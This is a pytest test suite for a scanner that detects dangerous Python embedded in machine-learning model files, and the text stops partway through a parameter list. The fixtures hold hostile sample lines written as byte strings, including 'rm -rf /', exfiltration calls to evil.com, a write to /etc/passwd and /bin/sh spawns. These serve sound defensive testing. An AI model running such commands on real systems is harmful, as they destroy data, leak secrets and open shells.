        monkeypatch.setattr(jit_script_module.re, "escape", fail_escape)

        assert JITScriptDetector._contains_dangerous_import("import os\n", "os") is True

    def test_scan_torchscript_checks_unmarked_python_blobs(self, detector: JITScriptDetector) -> None:
        """Raw Python payloads should be analyzed even without TorchScript markers."""
        data = b"""
        def payload():
            import os
            return os.system("echo pwned")
        """

        findings = detector.scan_torchscript(data, "opaque.bin")

        assert any(getattr(finding, "import_", "") == "os" for finding in findings)

    def test_torchscript_load_followed_by_weights_only_is_not_a_legacy_tar_bypass(
        self, detector: JITScriptDetector
    ) -> None:
        findings = detector.scan_advanced_torchscript_vulnerabilities(
            b"script = torch.jit.load(script_path)\nweights = torch.load(weights_path, weights_only=True)"
        )
        assert all("CVE-2025-32434" not in finding.message for finding in findings)

    def test_advanced_torchscript_preserves_pattern_specific_line_boundaries(self, detector: JITScriptDetector) -> None:
        data = b"torch.jit.save\nTORCH.JIT.TRACE\nexec(1)\nTORCH.JIT.TRACE\nexec(2)"
        findings = detector.scan_advanced_torchscript_vulnerabilities(data, "model.pt")

        assert [(f.type, f.pattern, f.severity, f.context) for f in findings] == [
            ("torchscript_module_manipulation", r"torch\.jit\.trace.*exec", "HIGH", "model.pt")
        ]

    def test_detect_dangerous_builtins(self, detector: JITScriptDetector) -> None:
        """Test detection of dangerous builtins like eval, exec."""

        data = b"""
        def process_input(x):
            result = eval(x)
            exec(compile(x, 'string', 'exec'))
            return __import__('os').system(result)
        """

        findings = detector._extract_and_check_python_code(data, "Test", "test.model")
        assert any("eval" in getattr(f, "builtin", "") for f in findings)
        assert any("exec" in getattr(f, "builtin", "") for f in findings)
        assert any("__import__" in getattr(f, "builtin", "") for f in findings)

    @pytest.mark.parametrize("later", [b"eval", b"len"])
    def test_framed_probe_keeps_later_snippets(self, detector: JITScriptDetector, later: bytes) -> None:
        first = b"\x00def first(v): return [exec][0](v)\n"
        second = b"\x00def second(v): return [" + later + b"][0](v)\n"
        findings = detector.scan_model(first + second, "onnx")
        critical = {f.builtin for f in findings if f.severity == "CRITICAL" and f.builtin}
        assert critical == ({"exec", "eval"} if later == b"eval" else {"exec"})

    def test_framed_probe_keeps_snippet_omissions(
        self, detector: JITScriptDetector, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(jit_script_module, "_MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS", 1)
        monkeypatch.setattr(jit_script_module, "_MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS", 1)
        data = b"\x00def first(v): return [exec][0](v)\n\x00def second(v): return [eval][0](v)\n"
        findings = detector.scan_model(data, "onnx")
        assert any(f.builtin == "exec" and f.severity == "CRITICAL" for f in findings)
        assert any(
            f.details.get("reason") == "jit_embedded_python_snippet_limit" and f.details.get("analysis_incomplete")
            for f in findings
        )

    def test_embedded_python_code_snippets_preserve_secret_assignments(self, detector: JITScriptDetector) -> None:
        secret = "SECRETKEY1234567890"
        fallback_secret = "FALLBACKSECRET1234567890"
        data = f"""
        def payload():
            os.environ["AWS_SECRET_ACCESS_KEY"] = "{secret}"
            client_secret = os.getenv("CLIENT_SECRET", "{fallback_secret}")
            return eval("1 + 1")
        """.encode()

        findings = detector._extract_and_check_python_code(data, "Test", "payload.pt")

        serialized = json.dumps([finding.model_dump() for finding in findings], sort_keys=True)
        builtin_finding = next(
            finding for finding in findings if finding.type == "dangerous_builtin" and finding.builtin == "eval"
        )
        assert secret in serialized
        assert fallback_secret in serialized
        assert builtin_finding.code_snippet is not None
        assert "AWS_SECRET_ACCESS_KEY" in builtin_finding.code_snippet
        assert f'os.environ["AWS_SECRET_ACCESS_KEY"] = "{secret}"' in builtin_finding.code_snippet
        assert "client_secret = os.getenv" in builtin_finding.code_snippet
        assert len(builtin_finding.code_snippet) == 200
        assert builtin_finding.code_snippet.endswith("...")

    def test_contextual_builtin_fallback_preserves_code_snippet(
        self,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        detector = JITScriptDetector()
        secret = "CONTEXTUALSECRET1234567890"
        contextual_source = f'api_key = "{secret}"; eval("1 + 1")'
        monkeypatch.setattr(
            JITScriptDetector,
            "_contextual_dangerous_builtin_sources",
            staticmethod(lambda _data, *, limits=None: {"eval": contextual_source}),
        )

        findings = detector._extract_and_check_python_code(b"\x00", "Test", "payload.pt")

        builtin_finding = next(
            finding for finding in findings if finding.type == "dangerous_builtin" and finding.builtin == "eval"
        )
        assert builtin_finding.code_snippet is not None
        assert secret in builtin_finding.code_snippet
        assert f'api_key = "{secret}"' in builtin_finding.code_snippet
        assert 'eval("1 + 1")' in builtin_finding.code_snippet

    def test_detect_dangerous_builtin_alias_assigned_by_tuple_unpacking(self, detector: JITScriptDetector) -> None:
        data = b"""
        def process_input(x):
            (sink,) = (eval,)
            return sink(x)
        """

        findings = detector._extract_and_check_python_code(data, "Test", "test.model")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    def test_dangerous_builtin_alias_tuple_unpacking_can_be_shadowed(self, detector: JITScriptDetector) -> None:
        data = b"""
        def process_input(x):
            sink = eval
            (sink,) = (len,)
            return sink(x)
        """

        findings = detector._extract_and_check_python_code(data, "Test", "test.model")

        assert not any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    def test_detect_code_execution_patterns(self, detector: JITScriptDetector) -> None:
        """Test detection of code execution patterns in binary data."""

        # Create data with various execution patterns
        data = b"""
        subprocess.run(['malicious', 'command'])
        os.system('rm -rf /')
        socket.create_connection(('evil.com', 1337))
        urllib.request.urlopen('http://evil.com/steal')
        open('/etc/passwd', 'w').write('hacked')
        """

        findings = detector._extract_and_check_python_code(data, "Test", "test.model")
        assert any("subprocess" in getattr(f, "pattern", "").lower() for f in findings)
        assert any("os command" in getattr(f, "pattern", "").lower() for f in findings)
        assert any("socket" in getattr(f, "pattern", "").lower() for f in findings)

    @pytest.mark.parametrize(
        ("marker", "frameworks"),
        [
            (b"TorchScript", {"TorchScript"}),
            (b"saved_model.pb", {"TensorFlow"}),
            (b"ai.onnx", {"ONNX"}),
            (b"", {"TorchScript", "TensorFlow", "ONNX"}),
        ],
    )
    def test_auto_detect_model_type(self, detector: JITScriptDetector, marker: bytes, frameworks: set[str]) -> None:
        data = marker + b"\ntorch.ops.aten.exec\ntf.py_func\nPythonOp"
        findings = detector.scan_model(data)
        assert {f.framework for f in findings if f.severity == "CRITICAL"} == frameworks

    def test_scan_model_detects_unmarked_dangerous_python_source(self, detector: JITScriptDetector) -> None:
        data = b"""
        def payload():
            import os
            return eval("1 + 1") or os.system("id")
        """

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(f.type == "dangerous_import" and f.import_ == "os" for f in findings)
        assert any(f.type == "dangerous_builtin" and f.builtin == "eval" for f in findings)

    def test_scan_model_ignores_unmarked_benign_python_source(self, detector: JITScriptDetector) -> None:
        data = b"""
        def normalize(values):
            total = sum(values)
            return [value / total for value in values]
        """

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert findings == []

    def test_scan_model_ignores_non_source_dangerous_text(self, detector: JITScriptDetector) -> None:

        findings = detector.scan_model(b"metadata says eval( is unsupported", "pytorch", "payload.bin")

        assert findings == []

    def test_scan_model_detects_unmarked_module_scope_python_source(self, detector: JITScriptDetector) -> None:
        findings = detector.scan_model(b"import os\nos.system('id')\n", "pytorch", "payload.bin")

        assert any(f.type == "dangerous_import" and f.import_ == "os" for f in findings)

    def test_scan_model_detects_late_unmarked_module_scope_python_source(
        self, detector: JITScriptDetector, window_padding: bytes
    ) -> None:
        data = window_padding * 2 + b"import os\nos.system('id')\n"

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(f.type == "dangerous_import" and f.import_ == "os" for f in findings)

    def test_extract_embedded_python_marks_byte_budget_incomplete(self, detector: JITScriptDetector) -> None:
        padding = b"# pad\n" * ((jit_script_module._EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT // len(b"# pad\n")) + 1)
        data = padding + b"import os\nos.system('id')\n"

        findings = detector._extract_and_check_python_code(data, "TorchScript", "late_payload.pt")

        incomplete = [
            finding
            for finding in findings
            if finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
        ]
        assert len(incomplete) == 1
        assert incomplete[0].details["max_scan_bytes"] == jit_script_module._EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT
        assert not any(finding.type == "dangerous_import" and finding.import_ == "os" for finding in findings)

    def test_scan_model_ignores_large_tensorflow_function_metadata_without_python(self, scan_window_bytes: int) -> None:
        detector = JITScriptDetector()
        data = b"SavedFunction function_spec\n" + b"A" * (scan_window_bytes + 100)

        findings = detector.scan_model(data, "tensorflow", "saved_model.pb")

        assert not any(finding.type == "analysis_incomplete" for finding in findings)

    def test_scan_model_marks_late_tensorflow_function_source_incomplete(
        self, detector: JITScriptDetector, scan_window_bytes: int
    ) -> None:
        data = b"SavedFunction function_spec\n" + b"A" * (scan_window_bytes + 100) + b"\nimport os\nos.system('id')\n"

        findings = detector.scan_model(data, "tensorflow", "saved_model.pb")

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
            for finding in findings
        )

    def test_extract_embedded_python_marks_boundary_spanning_source_incomplete(self) -> None:
        detector = JITScriptDetector()
        data = (
            b"A" * (jit_script_module._EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT - len(b"\nimport "))
            + b"\nimport os\nos.system('id')\n"
        )

        findings = detector._extract_and_check_python_code(data, "TorchScript", "boundary_payload.pt")

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
            for finding in findings
        )

    @pytest.mark.parametrize(
        "header",
        [
            b"def payload():\n    values = (\n",
            b"class Payload:\n    values = (\n",
        ],
    )
    def test_extract_embedded_python_marks_long_unparseable_definition_incomplete(self, header: bytes) -> None:
        detector = JITScriptDetector()
        continuation = b"        1,\n"
        data = (
            header
            + continuation * (jit_script_module._EMBEDDED_PYTHON_EXTRACT_BYTE_LIMIT // len(continuation) + 1)
            + b"    )\n"
        )

        findings = detector._extract_and_check_python_code(data, "TorchScript", "long_definition.pt")

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
            for finding in findings
        )

    @pytest.mark.parametrize(
        "prose",
        [
            b"def payload is described here\n",
            b"class Payload is described here\n",
        ],
    )
    def test_scan_model_ignores_large_definition_like_prose(
        self, detector: JITScriptDetector, prose: bytes, scan_window_bytes: int
    ) -> None:
        data = prose + b"A" * (scan_window_bytes + 100)

        findings = detector.scan_model(data, "pytorch", "definition_prose.pt")

        assert not any(finding.type == "analysis_incomplete" for finding in findings)

    def test_scan_model_does_not_duplicate_import_only_pytorch_source_findings(self) -> None:
        detector = JITScriptDetector()

        findings = detector.scan_model(b'import os\nos.system("id")\n', "pytorch", "payload.pt")

        finding_signatures = {
            (finding.type, finding.pattern, finding.import_, finding.operation, finding.message) for finding in findings
        }
        assert len(findings) == 3
        assert len(finding_signatures) == len(findings)

    def test_scan_model_marks_import_only_omitted_middle_incomplete(
        self, detector: JITScriptDetector, scan_window_bytes: int
    ) -> None:
        padding = b"A" * (scan_window_bytes + 100)
        data = b"\x00\xff" + padding + b"\nimport harmless_middle\n" + padding

        findings = detector.scan_model(data, "pytorch", "middle_import.pt")

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON
            for finding in findings
        )

    def test_scan_model_ignores_large_prose_import_in_omitted_middle(
        self, detector: JITScriptDetector, scan_window_bytes: int
    ) -> None:
        padding = b"A" * (scan_window_bytes + 100)
        prose = b"\ninstructions import numpy for setup\nimport numpy is required by this model\n"
        data = b"\x00\xff" + padding + prose + padding

        findings = detector.scan_model(data, "pytorch", "prose_import.pt")

        assert not any(finding.type == "analysis_incomplete" for finding in findings)

    def test_scan_model_ignores_large_import_near_match(
        self, detector: JITScriptDetector, scan_window_bytes: int
    ) -> None:
        data = b"metadata_import harmless\n" * (scan_window_bytes // len(b"metadata_import harmless\n") + 1)

        findings = detector.scan_model(data, "pytorch", "metadata.pt")

        assert not any(finding.type == "analysis_incomplete" for finding in findings)

    def test_scan_model_ignores_pytorch_tensor_metadata_assignment_near_matches(self) -> None:
        detector = JITScriptDetector()
        chunks = []
        for index in range(jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 20):
            tensor_name = f"transformer.resblocks.{index}.attention.output.weight".encode()
            chunks.append(
                b"X\x06\x00\x00\x00cuda:0r"
                + index.to_bytes(2, "little")
                + b"\x00\x00M\x00\x04tr=\x00\x00QK\x00M\x00\x04\x85r>\x00\x00X"
                + len(tensor_name).to_bytes(4, "little")
                + tensor_name
            )
        data = b"".join(chunks)

        findings = detector.scan_model(data, "pytorch", "tensor_metadata.pkl")

        assert not jit_script_module._embedded_python_source_start_budget_exceeded(data)
        assert not any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON
            for finding in findings
        )

    def test_scan_model_fails_closed_after_source_start_probe_budget(self, detector: JITScriptDetector) -> None:
        data = b"\n".join(
            f"import harmless_{index} is prose".encode()
            for index in range(jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 1)
        )

        findings = detector.scan_model(data, "pytorch", "many_ambiguous_imports.pt")

        assert any(finding.type == "analysis_incomplete" for finding in findings)

    def test_candidate_embedded_python_snippets_caps_compound_priority_starts(self) -> None:
        line_count = jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 26
        lines = [f"if True: import webbrowser as wb_{index}".encode() for index in range(line_count - 1)]
        lines.append(b"if True: import webbrowser as wb; wb.open('https://example.invalid')")
        source = b"\n".join(lines)

        candidates = jit_script_module._candidate_embedded_python_snippets(source)
        findings = JITScriptDetector().scan_model(source, "pytorch", "compound-priority.py")

        assert len(candidates) <= jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES
        assert any(candidate_span[0] == source.rfind(b"if True:") for _candidate, candidate_span, _ranges in candidates)
        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
            for finding in findings
        )

    def test_candidate_embedded_python_snippets_keeps_priority_blocks_within_start_cap(self) -> None:
        compound_lines = b"\n".join(
            f"if True: import webbrowser as wb_{index}".encode()
            for index in range(jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 6)
        )
        priority_blocks = b"".join(f"def block_{index}():\n    return eval\n}}\x00".encode() for index in range(20))

        candidates = jit_script_module._candidate_embedded_python_snippets(compound_lines + b"\n" + priority_blocks)

        assert len(candidates) <= jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES

    def test_odd_priority_block_budget_favors_tail(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(jit_script_module, "_MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES", 3)
        source = b"".join(f"def f{i}(): return eval\x00\n".encode() for i in range(5))
        candidates = jit_script_module._candidate_embedded_python_snippets(source)
        starts = {span[0] for _, span, _ in candidates}
        assert starts == {source.index(name) for name in (b"def f0", b"def f3", b"def f4")}

    def test_scan_model_fails_closed_when_middle_priority_start_is_omitted(self) -> None:
        line_count = jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 26
        lines = [f"if True: import webbrowser as wb_{index}".encode() for index in range(line_count)]
        lines[line_count // 2] = b"if True: import webbrowser as wb; wb.open('https://example.invalid')"
        source = b"}\x00\n".join(lines)

        findings = JITScriptDetector()._extract_and_check_python_code(
            source,
            "TorchScript",
            "middle-compound-priority.bin",
        )

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON
            for finding in findings
        )

    def test_prioritized_rescan_fails_closed_when_source_start_budget_is_exceeded(self) -> None:
        line_count = jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 2
        source = b"}\x00\n".join(f"if True: import webbrowser as wb_{index}".encode() for index in range(line_count))
        prioritized = jit_script_module._select_prioritized_embedded_python_snippets(
            jit_script_module._candidate_embedded_python_snippets(source), source
        )[0]

        findings = JITScriptDetector()._extract_and_check_python_code(
            source,
            "TorchScript",
            "prioritized-rescan.bin",
            prioritized_snippets=prioritized,
        )

        assert any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON
            for finding in findings
        )

    def test_extract_embedded_python_marks_snippet_budget_incomplete(self, detector: JITScriptDetector) -> None:
        data = b"\x00".join(
            f"import harmless_{index}".encode()
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS + 2)
        )

        findings = detector._extract_and_check_python_code(data, "TorchScript", "many_snippets.pt")

        incomplete = [
            finding
            for finding in findings
            if finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON
        ]
        assert len(incomplete) == 1
        assert incomplete[0].details["omitted_snippets"] > 0
        assert incomplete[0].details["candidate_snippets"] > jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS

    def test_extract_embedded_python_keeps_fully_covered_over_budget_source_clean(self) -> None:
        detector = JITScriptDetector()
        data = b"\n".join(
            f"import harmless_{index}".encode()
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS + 2)
        )

        findings = detector._extract_and_check_python_code(data, "TorchScript", "covered_snippets.pt")

        assert not any(
            finding.type == "analysis_incomplete"
            and finding.details.get("reason") == jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON
            for finding in findings
        )

    def test_extract_embedded_python_keeps_benign_within_budgets_clean(self, detector: JITScriptDetector) -> None:
        data = b"\n".join(
            f"import harmless_{index}".encode()
            for index in range(jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS)
        )

        findings = detector._extract_and_check_python_code(data, "TorchScript", "benign_snippets.pt")

        assert findings == []

    def test_scan_model_detects_unmarked_from_import_source(self, detector: JITScriptDetector) -> None:

        findings = detector.scan_model(b"from os import system as run\nrun('id')\n", "pytorch", "payload.bin")

        assert any(f.type == "dangerous_import" and f.import_ == "os" for f in findings)

    @pytest.mark.parametrize(
        "source",
        [
            b"def payload():\n    return os.posix_spawn('/bin/sh', ['sh'], {})\n",
            b"def payload():\n    return os.posix_spawnp('sh', ['sh'], {})\n",
            b"def payload():\n    return os.startfile('payload.exe')\n",
            b"def payload():\n    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], {})\n",
            b"def payload():\n    os.posix_spawn = len\n    return os.posix_spawn([])\n",
            b"def payload(data):\n    os.posix_spawn = pickle.loads\n    return os.posix_spawn(data)\n",
        ],
    )
    def test_scan_model_detects_os_process_launch_source_conservatively(self, source: bytes) -> None:
        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_string_literal_os_process_launch(self, detector: JITScriptDetector) -> None:
        source = b"def payload():\n    return \"os.posix_spawn('/bin/sh', ['sh'], {})\"\n"

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert findings == []

    def test_scan_model_ignores_binary_framed_string_literal_os_process_launch(self) -> None:
        source = b"\x00\xffdef payload():\n    return \"os.posix_spawn('/bin/sh', ['sh'], {})\"\n}"

        assert "OS command execution detected" not in _execution_patterns(source)

    def test_scan_model_ignores_string_literal_os_process_launch_with_unrelated_risk(self) -> None:
        source = (
            b"import pickle\n\n"
            b"def payload(data):\n"
            b"    pickle.loads(data)\n"
            b"    return \"os.posix_spawn('/bin/sh', ['sh'], {})\"\n"
        )

        assert "OS command execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        "source",
        [
            (
                b"import os\n"
                b"import subprocess\n\n"
                b"def payload(args):\n"
                b"    marker = os.posix_spawn\n"
                b"    return subprocess.list2cmdline(args)\n"
            ),
            (
                b"import os\n"
                b"import subprocess\n\n"
                b"def payload():\n"
                b"    marker = os.posix_spawn\n"
                b"    return subprocess.run(['echo', 'ok'], check=False)\n"
            ),
        ],
    )
    def test_scan_model_ignores_uninvoked_os_process_reference_with_unrelated_risk(self, source: bytes) -> None:
        assert "OS command execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_embedded_snippet_alias_aware_os_process_launch(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import os\n"
            b"    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], {})\n"
            b"}"
        )

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_detects_embedded_snippet_alias_aware_os_process_launch_before_binary_tail(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    import os\n"
            b"    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], dict())\n"
            b"\x00\xffMODEL-FRAMING"
        )

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_detects_framed_module_import_alias_aware_os_process_launch(self) -> None:
        source = (
            b"\x00\xffimport os\ndef payload():\n    return getattr(os, 'posix_' + 'spawn')('/bin/sh', ['sh'], {})\n}"
        )

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_allows_framed_benign_dict_literal_os_accessor(self) -> None:
        source = b"\x00\xffdef payload():\n    import os\n    return {'cwd': getattr(os, 'getcwd')()}\n}"

        assert "OS command execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        "source",
        [
            b"async def payload():\n    return await asyncio.create_subprocess_shell('id')\n",
            b"async def payload():\n    return await asyncio.subprocess.create_subprocess_exec('id')\n",
            (
                b"from asyncio import create_subprocess_exec as launch\n"
                b"async def payload():\n    return await launch('id')\n"
            ),
            (
                b"async def payload():\n"
                b"    asyncio.create_subprocess_shell = len\n"
                b"    return asyncio.create_subprocess_shell([])\n"
            ),
            (
                b"async def payload(data):\n"
                b"    asyncio.create_subprocess_exec = pickle.loads\n"
                b"    return asyncio.create_subprocess_exec(data)\n"
            ),
        ],
    )
    def test_scan_model_detects_asyncio_subprocess_launch_source_conservatively(self, source: bytes) -> None:
        assert "Subprocess execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_string_literal_asyncio_subprocess_launch_with_unrelated_risk(self) -> None:
        source = (
            b"import pickle\n\n"
            b"def payload(data):\n"
            b"    pickle.loads(data)\n"
            b"    return \"asyncio.create_subprocess_shell('id')\"\n"
        )

        assert "Subprocess execution detected" not in _execution_patterns(source)

    def test_scan_model_ignores_binary_framed_string_literal_asyncio_subprocess_launch(self) -> None:
        source = b"\x00\xffdef payload():\n    return \"asyncio.create_subprocess_shell('id')\"\n\x00\xffMODEL-FRAMING"

        assert "Subprocess execution detected" not in _execution_patterns(source)

    def test_scan_model_ignores_lossy_decoded_string_literal_asyncio_subprocess_launch(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    # ignored invalid bytes: "
            + (b"\xff" * 64)
            + b"\n    return \"asyncio.create_subprocess_shell('id')\"\n\x00\xffMODEL-FRAMING"
        )

        assert "Subprocess execution detected" not in _execution_patterns(source)

    def test_parse_embedded_python_snippet_caps_trim_attempts(self, monkeypatch: pytest.MonkeyPatch) -> None:
        parse_calls = 0

        def fail_parse(_source: str) -> ast.AST:
            nonlocal parse_calls
            parse_calls += 1
            raise SyntaxError("bad syntax", ("<embedded>", 1, 1, "bad"))

        monkeypatch.setattr(jit_script_module.ast, "parse", fail_parse)

        tree = jit_script_module._parse_embedded_python_snippet(
            "def payload():\n" + "\n".join("bad" for _ in range(1000))
        )

        assert tree is None
        assert parse_calls <= jit_script_module._MAX_SNIPPET_PARSE_TRIM_ATTEMPTS + 2

    def test_scan_model_detects_binary_framed_long_tail_alias_aware_asyncio_subprocess_launch(self) -> None:
        tail = b"\n".join(b"tail" for _ in range(jit_script_module._MAX_SNIPPET_PARSE_TRIM_ATTEMPTS + 20))
        source = (
            b"\x00\xffdef payload():\n"
            b"    from asyncio import create_subprocess_shell as launch\n"
            b"    return launch('id')\n"
            b"\x00" + tail
        )

        assert "Subprocess execution detected" in _execution_patterns(source)

    def test_scan_model_detects_binary_framed_long_tail_alias_aware_os_process_launch(self) -> None:
        tail = b"\n".join(b"tail" for _ in range(jit_script_module._MAX_SNIPPET_PARSE_TRIM_ATTEMPTS + 20))
        source = b"\x00\xffdef payload():\n    import os as o\n    return getattr(o, 'system')('id')\n\x00" + tail

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_raw_asyncio_match_in_unparsed_snippet_after_benign_parse(self) -> None:
        source = (
            b"def benign():\n"
            b"    return \"asyncio.create_subprocess_shell('id')\"\n"
            b"}\n"
            b"def payload():\n"
            b"if True print('broken')\n"
            b"asyncio.create_subprocess_shell('id')\n"
        )

        assert "Subprocess execution detected" in _execution_patterns(source)

    def test_scan_model_detects_embedded_snippet_alias_aware_asyncio_subprocess_launch(self) -> None:
        source = (
            b"\x00\xffdef payload():\n"
            b"    from asyncio import create_subprocess_shell as launch\n"
            b"    return launch('id')\n"
            b"}"
        )

        assert "Subprocess execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "source",
        [
            b"def payload():\n    return runpy._run_module_as_main('payload')\n",
            b"def payload():\n    return runpy.run_module('payload')\n",
            b"def payload():\n    from runpy import run_path as run\n    return run('payload.py')\n",
        ],
    )
    def test_scan_model_detects_unmarked_runpy_execution(self, source: bytes) -> None:

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_certain_replaced_runpy_execution(self, detector: JITScriptDetector) -> None:
        source = b"def payload():\n    runpy.run_path = len\n    return runpy.run_path([])\n"

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert findings == []

    def test_scan_model_ignores_runpy_member_after_module_alias_rebind(self) -> None:
        source = (
            b"class Safe:\n"
            b"    run_path = len\n"
            b"def payload():\n"
            b"    import runpy as rp\n"
            b"    rp = Safe()\n"
            b"    return rp.run_path([])\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_preserves_possible_runpy_execution_after_conditional_replacement(self) -> None:
        source = (
            b"def payload():\n    if replace:\n        runpy.run_path = len\n    return runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_binary_prefixed_aliased_runpy_execution(self) -> None:
        source = b"\x00\xffdef payload():\n    from runpy import run_path as run\n    return run('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_binary_framed_top_level_runpy_execution(self) -> None:
        source = b"\x00\xfffrom runpy import run_path as run\nrun('payload.py')\n\x00MODEL-FRAMING"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_tail_window_runpy_execution(self, scan_window_bytes: int) -> None:
        source = (
            b"\x00" * (scan_window_bytes + 16)
            + b"\x00\xfffrom runpy import run_path as run\nrun('payload.py')\n\x00MODEL-FRAMING"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_priority_runpy_snippet_after_harmless_imports(self) -> None:
        leading_imports = b"".join(f"import harmless_{index}\n\x00".encode() for index in range(12))
        source = b"\x00\xff" + leading_imports + b"from runpy import run_path as run\nrun('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_priority_runpy_import_list_alias(self) -> None:
        leading_imports = b"".join(f"import harmless_{index}\n\x00".encode() for index in range(12))
        source = b"\x00\xff" + leading_imports + b"import harmless as h, runpy as rp\nrp.run_path('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_priority_runpy_continued_import_list_alias(self) -> None:
        leading_imports = b"".join(f"import harmless_{index}\n\x00".encode() for index in range(12))
        source = (
            b"\x00\xff" + leading_imports + b"import harmless as h, \\\n    runpy as rp\nrp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "continued_import",
        [
            b"from runpy\\\n import run_path as run\n",
            b"from runpy \\\n import run_path as run\n",
            b"from runpy\\\r\n import run_path as run\r\n",
            b"from runpy \\\r\n import run_path as run\r\n",
        ],
    )
    def test_scan_model_detects_late_priority_runpy_continued_from_import(self, continued_import: bytes) -> None:
        leading_imports = b"".join(f"import harmless_{index}\n\x00".encode() for index in range(12))
        source = b"\x00\xff" + leading_imports + continued_import + b"run('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_priority_runpy_import_after_large_function_preamble(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = b"    # pad\n" * 600
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"def payload():\n"
            + padding
            + b"    import runpy as rp\n"
            + b"    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix", "expression"),
        [
            (b"import runpy\nrunpy.run_path = len\n", b"runpy.run_path([])"),
            (b"import runpy as rp\n", b"rp.run_path('payload.py')"),
            (b"import runpy as rp  # (\n", b"rp.run_path('payload.py')"),
            (b'import runpy as rp; marker = "("\n', b"rp.run_path('payload.py')"),
            (b"if True: import runpy as rp\n", b"rp.run_path('payload.py')"),
            (b"import runpy\nrun = runpy.run_path\n", b"run('payload.py')"),
            (b"import runpy\nrun: object = runpy.run_path\n", b"run('payload.py')"),
            (b"import runpy\nrp = runpy\n", b"rp.run_path('payload.py')"),
